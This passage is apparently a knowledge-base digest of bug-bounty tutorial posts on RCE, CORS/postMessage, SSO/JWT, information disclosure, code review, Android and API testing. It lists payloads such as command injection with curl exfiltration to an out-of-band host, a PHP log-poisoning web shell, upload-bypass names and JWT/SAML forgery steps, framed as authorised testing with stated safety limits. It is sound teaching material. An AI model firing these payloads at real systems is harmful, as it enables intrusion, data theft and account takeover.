- Forced browsing as low-priv: `ffuf -u https://target/FUZZ -H 'Cookie: session=<user>' -mc 200,302 -w /usr/share/seclists/Discovery/Web-Content/AdminPanels.txt`; also `/admin`, `/api/internal/...`. "Hidden is not protected."
- Verb/version gaps: protected GET but unprotected POST/PUT; `/v1/` lacking `/v2/`'s check: `for v in v1 v2 internal; do curl -s -H 'Cookie: session=<user>' https://target/api/$v/admin/users -o /dev/null -w "$v %{http_code}\n"; done`.
- Params to flip/add: `role`, `is_admin`, `account_type`, `debug`.
- Referer/UI-only gating: controls that only hide buttons or check Referer.
- Multi-tenant: `GET /api/org/<OTHER-ORG-ID>/invoices` with a session in a different org (controlled org B).
- Passive BFLA discovery (HAR-replay route): replay each admin HAR request with the low-priv session; flag if still 200 with the same body (Floor §1.7: no intercepting proxy). Swagger parsing (Autoswagger) to enumerate every documented function for BFLA.
- Severity = push to concrete harm (money lost, data exposed, control gained) on own/test accounts.
### Maps to
- methodology/cards/vuln/business-logic-vulnerabilities.md, methodology/cards/vuln/bypass-payment-process.md, methodology/cards/vuln/mass-assignment-cwe-915.md, methodology/cards/vuln/idor.md, methodology/cards/vuln/403-and-401-bypasses.md, methodology/cards/vuln/web-api-pentesting.md, methodology/cards/vuln/race-condition.md; skills `business-logic`, `idor`, `api-misconfig`.

## Bug Bounty Bootcamp: Part 18 - Remote Code Execution
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-18-remote-code-execution/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-18-remote-code-execution.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — direct vs indirect RCE; safe proof; metacharacters; stop at minimal proof; defenses.
- What is RCE, and what are the paths to it? — direct (cmd injection, eval) vs indirect (upload shell, LFI+log poisoning, deserialization, SSTI, privileged SQLi, known CVEs).
- How does command injection work? — operator table, blind OOB confirmation with subdomain exfil.
- How does a file upload become a web shell? — stored-as-code AND executed-where-served; bypass list.
- How do path traversal and LFI reach RCE? — log poisoning, session/upload files, PHP wrappers.
- How do you escalate and report RCE? — identify whoami/hostname/OS, assess conceptually, minimal proof, stop.
- How is RCE prevented? — no shell / arg arrays, upload hardening, path canonicalization, patching, least privilege/sandbox.
- Tools of the Trade — Repeater+interactsh, commix, nuclei, ffuf upload fuzzing, weevely, tplmap/ysoserial/sqlmap, LinPEAS/pspy.
- Command & Payload Cheat Sheet; Good Practice; Hands-On; FAQ; Related (Parts 11, 14, 16, 17).
### Techniques, checks & commands
- Command-injection operators: `;` sequential, `|` pipe, `||` run-if-fail, `&&` run-if-success, `&` background, `$(...)` / backticks substitution, newline (`%0a`). Payloads: `;id |id ||id &&id `id` $(id) %0aid`.
- Blind OOB: `;nslookup `whoami`.x.oast.fun` (one word exfil via subdomain label); `;curl http://x.oast.fun/$(id|base64)`. Floor: prefer a bare `nslookup <unique>.oast` — exfiltrating output is beyond proof.
- `commix -u 'https://target/ping?host=127.0.0.1' --level 2` for speed; reproduce by hand with benign `id`/`nslookup` for report.
- Upload→shell conditions: file stored as server-executable code AND reachable at a path the server executes. Upload to static object storage = not RCE (maybe stored XSS via SVG/HTML).
- Upload bypass list: `shell.php.jpg`, `shell.pHp`, `shell.phtml`, `.php5`, `shell.php%00.jpg`, `shell.php;.jpg`, trailing dot/space, double extension, magic-byte polyglot (`GIF89a` header + code), `.htaccess` upload re-enabling exec for an allowed extension, path traversal in filename to land in an executable dir. Floor: prove with a file printing a unique marker, not a command shell; record the path for program cleanup.
- LFI→RCE (reference; writes attacker code into logs — operator decision): `curl https://target/ -A '<?php system($_GET["c"]); ?>'` then `curl 'https://target/?page=../../../../var/log/apache2/access.log&c=id'`; also predictable session/upload files; `php://filter`, `data://`, `expect://` wrappers.
- Known-CVE pass: `cat live.txt | nuclei -tags rce,cve -severity critical,high`.
- Escalation rule: confirm reliable execution, capture `id`/`hostname`/OOB, describe blast radius conceptually, STOP — no pivot, data reads, installs (LinPEAS/pspy only if program permits).
### Maps to
- methodology/cards/vuln/command-injection.md, methodology/cards/vuln/file-upload.md, methodology/cards/vuln/file-inclusion.md, methodology/cards/vuln/deserialization.md, methodology/cards/vuln/ssti-server-side-template-injection.md, methodology/cards/vuln/sql-injection.md; skills `rce`, `command-injection`, `file-upload`, `file-inclusion`.

## Bug Bounty Bootcamp: Part 19 - Same-Origin Policy Vulnerabilities
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-19-same-origin-policy-vulnerabilities/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-19-same-origin-policy-vulnerabilities.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — origin definition; five SOP relaxations; CORS headline; browser-proven read; postMessage; JSONP/CSWSH; fixes.
- What is the Same-Origin Policy? — scheme+host+port; SOP blocks the read, not the send (why CSRF exists).
- How is SOP relaxed — and where does each go wrong? — CORS, postMessage, document.domain, JSONP, WebSockets with their failure modes.
- CORS misconfigurations (the big one) — reflect+ACAC, null trust, weak subdomain regex, `*`+credentials misimplementation.
- postMessage, JSONP, document.domain, WebSockets — origin checks, callback leaks, sibling-subdomain trust, CSWSH.
- How do you find and prove these bugs? — per-mechanism test procedure; header-only reports rejected.
- How are these configured safely? — allowlists, exact origin compare, avoid JSONP/document.domain, WS Origin + CSRF token.
- Tools of the Trade — Repeater, CORScanner/Corsy, browser PoC page, DevTools, postMessage-tracker/DOM Invader, ws/wscat/Burp.
- Command & Payload Cheat Sheet; Good Practice; Hands-On; FAQ; Related (Parts 9, 18, 20).
### Techniques, checks & commands
- CORS probes (only on endpoints returning sensitive authenticated data): `curl -s -I https://target/api/me -H 'Origin: https://evil.com' | grep -i 'access-control-allow-'` → look for reflected ACAO + `Access-Control-Allow-Credentials: true`; `-H 'Origin: null'`; suffix bypass `-H 'Origin: https://target.com.evil.com'`; weak regex `^https://.*example.com` matches `example.com.evil.com`.
- `null` origin reachable from attacker-controlled sandboxed iframes / `data:` URLs.
- `*` + credentials is browser-forbidden, but servers that "fix" it by reflecting reintroduce the bug.
- Automation: `python3 CORScanner.py -u https://target -d`, `corsy -u https://target`.
- Proof = browser PoC on own origin: `fetch('https://target/api/me',{credentials:'include'}).then(r=>r.text()).then(d=>{document.body.innerText=d})` with controlled victim account. Floor: render in page only; the post's `new Image().src=collab?d=` exfil step is not needed for proof.
- postMessage: grep JS for `addEventListener('message', ...)`; check `event.origin` validation (missing, `indexOf`, `startsWith` = weak); severity depends on the sink (DOM sink → XSS, state change, secret echo). Test from own frame: `<iframe src="https://target/widget" id="f"></iframe><script>f.onload=()=>f.contentWindow.postMessage(JSON.stringify({type:'setToken',value:'<attacker-controlled>'}),'*');</script>`. Sender side: `postMessage(data,'*')` leaks to hostile frames.
- JSONP: find `callback=`/`jsonp=` params returning `callback(...)`; if it serves authenticated data, include as `<script>` from another origin = cross-origin leak.
- document.domain: page setting `document.domain` to parent lets any compromised/attacker-influenced sibling subdomain script it (deprecated in browsers but still check).
- CSWSH: `wscat -c 'wss://target/socket' -H 'Origin: https://evil.com' -H 'Cookie: session=<victim>'` — authenticated connect with foreign Origin = page on evil.com can open same socket.
- Tools: postMessage-tracker / DOM Invader to find handlers; DevTools Network to confirm data returned.
### Maps to
- methodology/cards/vuln/cors-bypass.md, methodology/cards/vuln/postmessage-vulnerabilities.md, methodology/cards/vuln/xssi-cross-site-script-inclusion.md, methodology/cards/vuln/websocket-attacks.md, methodology/cards/vuln/bypassing-sop-with-iframes-1.md, methodology/cards/tool/dom-invader.md; skills `cors`, `postmessage`, `websocket`, `xssi`.

## Bug Bounty Bootcamp: Part 20 - Single-Sign-On Security
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-20-single-sign-on-security/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-20-single-sign-on-security.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — IdP vs relying party/SP; OAuth (authz) vs OIDC (identity layer) vs SAML (XML); bug clusters; pre-account-takeover; SAML and JWT bug lists; defenses.
- How does SSO work? — user / IdP / SP; signed proof (code+tokens or assertion); every arrow is a trust transfer to redirect/forge/replay.
- OAuth 2.0 / OIDC bugs — loose redirect_uri, missing/unvalidated state, code/token leakage (Referer, logs, open redirect), implicit-flow fragment token exposure, email-based linking → pre-ATO.
- SAML bugs — signature stripping/exclusion, XSW, canonicalization comment injection, XXE in assertions, audience/recipient not checked.
- JWT bugs — alg:none, RS256→HS256, weak HMAC secret, kid/jku/x5u, missing exp/aud/iss checks.
- How are SSO bugs prevented? — exact redirect_uri, state + PKCE, verify email before linking, mandatory SAML sig + XSW resistance + no external entities + audience checks, pinned JWT alg/key + claims, audited libraries.
- Tools of the Trade — Repeater/Proxy, jwt_tool, hashcat/john, SAML Raider, jwt.io, .well-known discovery, interactsh.
- Command & Payload Cheat Sheet; Good Practice; Hands-On; FAQ (OAuth vs OIDC vs SAML, redirect_uri, state, pre-ATO, XSW/alg:none); Related (Parts 7, 15, 19).
### Techniques, checks & commands
- redirect_uri matrix (authorize endpoint, one variable at a time): `https://attacker.com`; `https://app.target.com.attacker.com`; `https://app.target.com@attacker.com`; `https://app.target.com/../attacker`; `https://app.target.com/callback/../../x`; `https://app.target.com/cb?next=//attacker.com` (open redirect on allowed host, Part 7); also extra path, subdomain, trailing slash, encoded chars. Signal: code delivered to controlled host → exchange → login as controlled victim.
- state: drop it entirely or reuse a fixed value → login CSRF / forced linking of attacker IdP identity to victim session.
- Leakage: code/token in URL leaking via `Referer`, logs, open redirect; implicit flow tokens in fragment readable by scripts/redirects.
- Pre-account-takeover: register local account with victim email (unverified), later SSO login with that email — merge = shared/owned account. Test whenever app offers both local + SSO for same email. Controlled accounts only.
- SAML (SAML Raider): decode base64 assertion → (1) remove `<Signature>` (stripping) (2) XSW: relocate signed element + inject second assertion (3) NameID comment injection `admin<!---->@target.com` (signed vs parsed split) (4) replay assertion to a different SP (audience/recipient) (5) XXE inside the assertion. Order: signature enforcement first, then wrapping/comments, then XXE.
- JWT via jwt_tool: `jwt_tool <token> -d` (decode, inspect exp/aud/iss); `-X a` (alg:none); `-X k -pk public.pem` (RS256→HS256 key confusion); `-C -d /usr/share/wordlists/rockyou.txt` (weak HS256 brute); `-T` (interactive claim tamper: sub/role); `--mode at` all-tests pass. Also hashcat/john for HS256 secret.
- kid/jku/x5u: point key location at attacker key; kid path traversal/SQLi.
- Missing claim checks (exp/aud/iss) → replay / cross-service token use.
- Capture codes/tokens only to own infrastructure; demonstrate takeover on own test accounts.
### Maps to
- methodology/cards/vuln/oauth-to-account-takeover.md, methodology/cards/vuln/saml-attacks.md, methodology/cards/vuln/saml-basics.md, methodology/cards/vuln/hacking-jwt-json-web-tokens.md, methodology/cards/vuln/account-takeover.md, methodology/cards/vuln/open-redirect.md, methodology/cards/vuln/xxe-xee-xml-external-entity.md; skills `oauth`, `saml`, `jwt`, `ato`, `auth-bypass`.

## Bug Bounty Bootcamp: Part 21 - Information Disclosure
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-21-information-disclosure/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-21-information-disclosure.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — definition; contextual impact; common sources; leaks as recon multipliers; how to find; escalate; prevent.
- What counts as information disclosure? — technical details, secrets, source code, user/business data; severity lives in the data.
- Where does information leak? — 9-row source table (errors, debug, VCS, backup/config, source maps/JS, dir listing, metadata, headers, public repos/artifacts).
- How do you find it? — provoke errors, sensitive paths, dump .git, grep JS/maps, search outside the app, review headers; history holds removed secrets.
- How do you judge and escalate impact? — decision tree: secret / source / version / IDs / PII / nothing.
- How is information disclosure prevented? — generic errors, no prod debug, block paths, no dir listing, vault + CI scanning + rotation, strip headers/metadata.
- Tools of the Trade — git-dumper, trufflehog/gitleaks, nuclei exposures/misconfiguration, SecretFinder/LinkFinder, ffuf/dirsearch, gau/waybackurls, exiftool, github-dorks/trufflehog github, key validators (enumerate-iam, provider CLIs).
- Command & Payload Cheat Sheet; Good Practice; Hands-On; FAQ; Related (Parts 5, 20, 22).
### Techniques, checks & commands
- Provoke errors: malformed input, wrong types, missing params, unexpected HTTP methods → stack traces leak framework/version, file paths, SQL, internal IPs.
- Sensitive paths: `.git/config`, `.git/HEAD`, `.svn/`, `.hg/`, `.env`, `.env.bak`, `backup.zip`, `config.php.bak`, `database.sql`, `.DS_Store`, `server-status`, `/actuator/env`, `/debug`, `phpinfo.php`, `web.config`, `settings.py`, `.old`, `.zip`, profilers. One-shot: `ffuf -u https://target/FUZZ -mc 200 -w - <<'EOF'` with that list on stdin.
- .git exposure: `curl -s https://target/.git/HEAD` → `ref: refs/heads/main` = exposed; `cat live.txt | nuclei -t http/exposures/ -silent`; `git-dumper https://target/.git ./loot`; `trufflehog filesystem ./loot --only-verified`; `gitleaks detect -s ./loot --no-banner`; `cd loot && git log -p | grep -iE 'api[_-]?key|secret|password|token|BEGIN .*PRIVATE'`. Exposed .git = two findings: source (offline review, Part 22) + history secrets.
- JS: pull every bundle + `.map`; `cat jsfiles.txt | while read u; do python3 SecretFinder.py -i "$u" -o cli; done`; LinkFinder for endpoints.
- Metadata: `exiftool` on images/docs → internal usernames, paths, locations, author names.
- Headers: `Server`, `X-Powered-By`, verbose cookies, internal IDs → versions→CVEs, IDs→IDOR.
- Outside the app: `trufflehog github --org=target-org --only-verified`; github-dorks; CI logs; S3/GCS buckets; Docker image layers; paste sites; gau/waybackurls for historic leaking URLs.
- Secret regexes: `AKIA[0-9A-Z]{16}` (AWS), `AIza[0-9A-Za-z_\-]{35}` (Google), `xox[baprs]-` (Slack), `ghp_` / `github_pat_` (GitHub), `-----BEGIN .* PRIVATE KEY-----`.
- Impact decision tree: working secret → access (see floor flag); source → offline audit; version → CVE; IDs/hosts → IDOR/SSRF feed; PII → quantify scope (floor: one redacted record); nothing actionable → report as low/info, never inflate.
- Post's key validation (`aws sts get-caller-identity` with leaked keys, enumerate-iam) = USING a secret — conflicts with this system's floor ("a secret is proven real and reachable, then reported — never used"). Record as reference; operator/program decides.
### Maps to
- methodology/cards/tech/git.md, methodology/cards/recon/github-leaked-secrets.md, methodology/cards/tech/debug-and-admin-endpoints.md, methodology/cards/tech/spring-actuators.md, methodology/cards/recon/wide-source-code-search.md, methodology/cards/tech/pentesting-web.md, methodology/cards/recon/fuzzing.md; skills `info-and-document-disclosure`, `token-scan`, `web2-recon`.

## Bug Bounty Bootcamp: Part 22 - Conducting Code Reviews
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-22-conducting-code-reviews/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-22-conducting-code-reviews.md
relevance: appsec-code-review
### Topics (complete)
- Key Takeaways — white-box finds what black-box can't; source acquisition; sources→sinks; dangerous-function grep; auth review; SAST as triage; prove on target.
- Why review code at all? — exact logic vs inference; reveals hidden endpoints/params/admin functions; pair snippet + live request.
- How do you get the source? — OSS deps/CMS/libraries (version→CVE + audit), leaks (.git, public/former-employee repos, CI artifacts, Docker layers), client JS bundles + source maps.
- The sources-to-sinks method — enumerate sources, enumerate sinks, trace path, flag unguarded/mis-sanitized paths.
- Grep for dangerous functions — per-risk sink table (cmd exec, SQL, deser, SSTI, file ops, SSRF, XSS, secrets).
- Review auth and access control deliberately — where checks live, correctness (ownership), auth logic (tokens, reset, SSO), mass assignment, trust boundaries.
- Using SAST tools — Semgrep, CodeQL, language linters; output = leads.
- How is a review turned into a report? — reproduce on prod → snippet + PoC + impact; if unreachable, explain path + constraints.
- Tools of the Trade — Semgrep, CodeQL, ripgrep, bandit/brakeman/gosec/phpcs-security-audit, retire.js/npm audit/dependency-check, git-dumper+trufflehog, jadx/sourcemapper, Burp.
- Command & Payload Cheat Sheet; Good Practice; Hands-On; FAQ; Related (Parts 17, 21, 25).
### Techniques, checks & commands
- CHECKLIST — code review pass (full):
  1. Acquire source: OSS dependency at the exact version (also check CVEs), leaked `.git`/repos/CI logs/Docker layers (Part 21), JS bundles + source maps (sourcemapper), APK via jadx (Part 23).
  2. Enumerate SOURCES: request params, headers, cookies, uploaded files, message-queue data, values read back from DB/storage (second-order).
  3. Enumerate SINKS: command exec, SQL, template render, deserialize, file read/write/include, outbound HTTP (SSRF), redirect, HTML output.
  4. Grep to sinks, trace each hit BACKWARD to a source; ask: validated/encoded/authorized on the way, and correct for that sink's context (encoding order, wrong-context sanitizer)? Most hits are safe (constants, sanitized) — keep only unguarded paths.
  5. Auth/authz review: where are checks enforced (middleware vs per-route vs scattered); list routes/methods missing them (sibling route/verb without the check); does the check verify object ownership or only "logged in" (IDOR); feature flags disabling controls.
  6. Auth logic: token signature/alg/claims verification; session handling; password reset; SSO `state` enforcement; email ownership verified before account linking.
  7. Mass assignment: do create/update handlers bind all fields or an explicit allowlist?
  8. Trust boundaries: which client values (price, role, flags) the server trusts.
  9. Secrets: grep code + full git history (`git log -p`, trufflehog).
  10. Run SAST (Semgrep / CodeQL / language linter), triage alerts as hypotheses, read surrounding code.
  11. Reproduce each confirmed path on the live target (Burp) — report code snippet + working request + impact; if not externally reachable, explain exploit path and constraints.
- ripgrep sink patterns:
  - exec/eval: `rg -n --pcre2 '\b(system|exec|popen|shell_exec|proc_open|child_process|Runtime\.exec|eval)\s*\('`
  - raw SQL: `rg -n -i "(query|execute|rawQuery)\(.*(\+|\$\{|%s|f\"|format)"` (also `.raw(`)
  - deserialization: `rg -n '(unserialize|pickle\.loads|readObject|Marshal\.load|BinaryFormatter)'`
  - SSTI: `rg -n '(render_template_string|Template\(|new Twig|createTemplate)'`
  - DOM XSS: `rg -n '(innerHTML|outerHTML|document\.write|dangerouslySetInnerHTML|insertAdjacentHTML)'`
  - file/path: `rg -n '(include|require|fopen|readFile|sendFile|File\()'`
  - secrets: `rg -n -i '(api[_-]?key|secret|passwd|password|token|BEGIN .*PRIVATE KEY)'`
  - SSRF: HTTP clients with user URLs (`requests.get`, `fetch`, `curl`); Python sinks also `subprocess`, `os.system`.
- Scanners: `semgrep --config auto .` (or `--config p/owasp-top-ten`); `codeql database create db --language=javascript --source-root .` then `codeql database analyze db codeql/javascript-queries --format=sarifv2.1.0 --output=out.sarif`; `bandit -r .` (Python); `brakeman -q .` (Rails); `gosec ./...` (Go); `retire --path .` (JS deps); npm audit, OWASP dependency-check, phpcs-security-audit (PHP).
- Custom Semgrep rule template: `rules: - id: user-input-to-exec / languages: [python] / message: user input reaches os.system / severity: ERROR / patterns: - pattern: os.system(...) - pattern-not: os.system("...")` (excludes constant-string calls).
### Maps to
- methodology/cards/tool/code-review-tools.md, methodology/cards/recon/wide-source-code-search.md, methodology/cards/tech/git.md, methodology/cards/vuln/mass-assignment-cwe-915.md, methodology/cards/vuln/idor.md; skills `bb-local-toolkit` (source code audit / language grep), `security-review`.

## Bug Bounty Bootcamp: Part 23 - Hacking Android Apps
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-23-hacking-android-apps/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-23-hacking-android-apps.md
relevance: mobile
### Topics (complete)
- Key Takeaways — APK is inspectable client code; lab; static first; Manifest/exported components; pinning bypass; Frida; common bug classes.
- How is an Android app structured? — APK zip: classes.dex, AndroidManifest.xml, resources/assets, native .so; mobile backends often expose extra/weaker endpoints.
- How do you set up an Android lab? — acquire APK (in-scope, legal), emulator/rooted test device, jadx/apktool/dex2jar, Burp + CA, Frida/objection.
- Static analysis: what to look for — secrets, endpoints/hosts (staging/internal), Firebase/S3/GCS, auth & crypto logic, debug flags/backdoors, local storage paths.
- The Manifest and exported components — activities, services, broadcast receivers, content providers; exported-without-caller-check = Android broken access control.
- Intercepting traffic and bypassing pinning — Burp CA; objection, Frida universal scripts, repackaging with network-security-config edits.
- Dynamic analysis with Frida — bypass checks, inspect runtime data, reach hidden logic; own device only.
- Common Android bug classes — secrets, insecure storage, exported components/intents, weak crypto, cleartext/broken TLS, WebView (JS bridges, file access), backend API bugs.
- Tools of the Trade — jadx/jadx-gui, apktool, dex2jar+JD-GUI, MobSF, Frida+objection, adb, drozer, nuclei/trufflehog, apkleaks.
- Command & Payload Cheat Sheet; Good Practice; Hands-On (InsecureBankv2, DIVA, OWASP MASTG crackmes); FAQ; Related (Parts 21, 22, 24).
### Techniques, checks & commands
- CHECKLIST — Android pass (full):
  1. Acquire: `adb shell pm list packages | grep target`; `adb shell pm path com.target.app`; `adb pull /data/app/.../base.apk target.apk` (or in-scope download).
  2. Fast triage: MobSF (permissions, exported components, secrets, insecure storage) + `apkleaks -f target.apk` (URLs/endpoints/secrets).
  3. Decompile: `jadx -d out target.apk`; `apktool d target.apk -o apktool_out` (resources+smali); dex2jar + JD-GUI alternate.
  4. Grep: `grep -rEi 'https?://|api[_-]?key|secret|token|firebaseio|s3\.amazonaws' out/ | sort -u`; also trufflehog/nuclei over extracted strings. Look for: hardcoded keys/tokens/signing keys/cloud creds; base URLs incl. staging/internal hosts and undocumented routes; Firebase/S3/GCS refs (test public read/write); custom/weak crypto, hardcoded keys/IVs, ECB, JWT handling; debug/test flags, backdoors; local storage paths.
  5. Manifest: `grep -A3 'android:exported="true"' apktool_out/AndroidManifest.xml`; dangerous permissions.
  6. Exported components: `adb shell am start -n com.target.app/.InternalActivity` (login bypass to internal screen); `adb shell content query --uri content://com.target.app.provider/users` (provider leak; also SQLi/path traversal in providers); services/receivers triggerable by crafted intent; drozer: `drozer console connect` → `run app.provider.finduri com.target.app`.
  7. Traffic: device/emulator Wi-Fi proxy to Burp + install Burp CA; if pinned: `objection -g com.target.app explore` → `android sslpinning disable`, `android root disable`; or `frida -U -f com.target.app -l frida-multiple-unpinning.js`; fallback repackage with network-security-config changed.
  8. Runtime: `android hooking watch class_method com.target.app.Crypto.decrypt --dump-args --dump-return`; Frida hooks to flip booleans, bypass root/tamper/feature gates, dump in-memory keys/tokens, call internal methods.
  9. Storage: plaintext shared prefs, SQLite, external storage, logs.
  10. Transport: cleartext HTTP, TLS validation disabled.
  11. WebView: JS bridges exposing native methods; file access enabling local file theft.
  12. Backend: feed every discovered endpoint into the API pass (Part 24) — mobile endpoints often have weaker auth.
- Floor: own device/emulator, in-scope app only; a compiled-in secret is reported (proven present/real), not used beyond program rules.
### Maps to
- methodology/cards/vuln/firebase-realtime-database.md, methodology/cards/vuln/web-api-pentesting.md, methodology/cards/recon/github-leaked-secrets.md; skills `apk-redteam-pipeline`, `sec-88` (Android pentest), `api-misconfig`. No web card for Android components (mobile → Output 1 only).

## Bug Bounty Bootcamp: Part 24 - API Hacking
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-24-api-hacking/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-24-api-hacking.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — API behind UI; REST vs GraphQL; endpoint discovery; BOLA/BFLA top; other risks; GraphQL specifics; defenses.
- What is an API, and REST vs GraphQL? — UI/mobile/3rd-party are all clients; REST resources+verbs vs single `/graphql` endpoint.
- How do you discover API endpoints? — JS + maps, APK, Swagger/OpenAPI/`/docs`/`/redoc`/`.well-known`/GraphQL schema, wayback/gau, pattern guessing `/v1`/`/v2`/`/internal`/`/admin`; old/hidden versions lag controls.
- API authentication — keys, bearer/JWT, OAuth, cookies; missing/weak auth, JWT flaws, scope/expiry/binding, key leakage.
- The OWASP API Top 10: access control at the center — BOLA (API1), BFLA (API5), broken auth (API2), excessive data exposure / property-level authz (API3), unrestricted resource consumption (API4), mass assignment, SSRF/unsafe consumption (API7).
- GraphQL-specific attacks — introspection, field suggestions, per-resolver authz gaps, batching rate-limit bypass, nested-query DoS, mutations.
- How are APIs secured? — object + function authz per request, minimal fields + field-level authz, writable-field allowlist, rate/cost/depth limits, introspection off in prod, strict tokens.
- Tools of the Trade — Autorize, Postman/Insomnia, kiterunner, arjun/Param Miner, mitmproxy2swagger, InQL/GraphQL Voyager/graphql-cop, clairvoyance, nuclei.
- Command & Payload Cheat Sheet; Good Practice; Hands-On; FAQ; Related (Parts 10, 17, 23).
### Techniques, checks & commands
- CHECKLIST — API pass (full):
  1. Inventory: JS bundles + source maps; APK endpoints (Part 23); specs at Swagger/OpenAPI, `/docs`, `/redoc`, `.well-known`; GraphQL introspection; wayback/gau history; guess `/api/v1` vs `/v2`, `/internal`, `/admin`. `kr scan https://target -w routes-large.kite -x 20` (kiterunner: API-aware method+path+content-type, beats dir brute); `nuclei -u https://target -tags exposure,api -silent`; mitmproxy2swagger to turn captured traffic into a spec; import spec into Postman/Insomnia to drive every operation.
  2. Auth: each endpoint unauthenticated; token validated?; guessable keys; JWT alg:none/key confusion/claims (Part 20); tokens that never expire, unbound to user, over-scoped; leaked keys from JS/repos/APKs — what they unlock (floor: report, don't use).
  3. BOLA: two controlled accounts, swap object IDs — `GET /api/v1/users/2048/cards` with A's token.
  4. BFLA: low-priv token on admin ops/other-role verbs — `POST /api/v1/admin/users` with user token; replay each captured HAR request with the other controlled session; flag if still 200 with the same body (Floor §1.7: no intercepting proxy).
  5. Version drift: same operation across `/v1`, `/v2`, internal prefixes — older routes miss current checks.
  6. Excessive data exposure: read raw JSON (`curl -s -H 'Authorization: Bearer <t>' https://target/api/users/me | jq`) — look for `isAdmin`, `ssn`, internal IDs, tokens not shown in UI.
  7. Mass assignment: `curl -s -X PATCH https://target/api/users/me -H 'Authorization: Bearer <t>' -H 'Content-Type: application/json' -d '{"name":"x","role":"admin","is_verified":true,"balance":999999}'`; discover fields with arjun/Param Miner.
  8. Rate limiting (API4): check throttling on brute/enumeration with a bounded burst only.
  9. SSRF/unsafe consumption (API7): any URL-taking field → Part 13.
  10. GraphQL: introspect `curl -s https://target/graphql -H 'Content-Type: application/json' -d '{"query":"query{__schema{types{name fields{name}}}}"}' | jq`; disabled → `clairvoyance https://target/graphql -o schema.json` (field-suggestion inference); map with InQL/GraphQL Voyager; graphql-cop misconfig checks; authz per resolver/field (BOLA/BFLA at field level); mutations for authz + mass assignment; batching array `[{"query":"mutation{login(user:\"a\",pass:\"1\"){token}}"},{...pass:\"2\"...}]` bypasses per-request throttling (OTP/login) — prove with a small bounded batch on own account; nested/recursive depth DoS = note only (floor).
  11. Carry all web classes (injection, SSRF, SSTI, auth) into API params.
### Maps to
- methodology/cards/vuln/web-api-pentesting.md, methodology/cards/vuln/graphql.md, methodology/cards/vuln/idor.md, methodology/cards/vuln/mass-assignment-cwe-915.md, methodology/cards/tech/swagger-openapi-ui.md, methodology/cards/vuln/rate-limit-bypass.md, methodology/cards/vuln/hacking-jwt-json-web-tokens.md; skills `api-misconfig`, `graphql`, `idor`, `web-fuzzing`.

## Bug Bounty Bootcamp: Part 25 - Automated Vulnerability Discovery with Fuzzers
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-25-automated-vulnerability-discovery-with-fuzzers/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-25-automated-vulnerability-discovery-with-fuzzers.md
relevance: web-bb-support
Existing note: skills/bb-doctrine-recon/references/_sources/bootcamp-ch25-fuzzing-notes.md already covers the model, position table, payload sources, detection workflow, pipeline, every cheat-sheet command, and doctrine. Only what that note LACKS is listed below.
### Topics (complete)
- Key Takeaways; What is fuzzing?; What kinds of fuzzers are there? (mutation/generation × dumb/smart); Web fuzzing in practice: what to fuzz; Choosing payloads and wordlists; Detecting hits: analyzing responses; Building a fuzzing pipeline; Why automation isn't enough; Tools of the Trade; Command & Payload Cheat Sheet; Good Practice and Common Pitfalls; Hands-On Practice; FAQ (fuzzing vs scanner, axes, what to fuzz, real hit vs noise, why manual still needed); Related (Parts 4, 5, 24). — all covered by the existing note.
### Techniques, checks & commands (delta vs existing note only)
- `-ac` = ffuf auto-calibration (learns the baseline noise response and auto-filters it) — the note uses `-ac` in commands without explaining it; pair with `-fs`/`-fw` when auto-calibration misjudges dynamic pages.
- Burp Intruder triage trick: fuzz a value with an injection list, then sort the results table by response length to spot the outlier.
- wfuzz's distinguishing strength: multiple simultaneous payload positions in one request (the note lists wfuzz only as a tool name).
- feroxbuster / dirsearch are recursive content-discovery tools (role not stated in note).
- Mutation fuzzers are only as good as their seeds; dumb fuzzers mostly surface crude crashes; coverage-guided smart fuzzers use feedback to reach deeper code paths (context only, non-web).
- Calibration exercise: run the target-vocabulary custom list and a generic SecLists list against the same host and compare hit counts — evidence for which list to keep.
- Pitfall wording: keep baselines + raw output as the PoC starting point (note says keep raw output as evidence; baseline retention not explicit).
- FAQ framing: fuzzer = exploration of unknown behavior; scanner (nuclei) = checklist of known signatures — use both.
### Maps to
- methodology/cards/recon/fuzzing.md, methodology/cards/tool/web-tool-wfuzz.md, methodology/cards/tool/burp-suite.md; skills `web-fuzzing`, `bb-doctrine-recon`.

## Bucket summary (bbb-b)
- posts covered: 13/13 (parts 13-25 all read in full). Caveat: part 16 source file lost all `{{...}}` expressions (Liquid rendering) — Jinja2/Twig payloads and the `{{7*7}}`/`{{7*'7'}}` probes are blank in the local copy; restored from standard knowledge and flagged [restored].
- new-card candidates:
  - information-disclosure (generic) — no vuln card for the class itself: error/stack-trace provocation, backup/config filename list (.bak/.old/.env.bak/database.sql/.DS_Store/.svn/.hg/server-status), file metadata (exiftool), header banners, secret-regex catalogue, impact decision tree. Today split across tech/git.md, recon/github-leaked-secrets.md, tech/debug-and-admin-endpoints.md.
  - broken-function-level-access-control / forced browsing (vertical privesc) — BFLA, forced browsing of unlinked admin routes, verb and API-version drift, Autorize-style replay; only scattered in idor.md / web-api-pentesting.md / 403-and-401-bypasses.md.
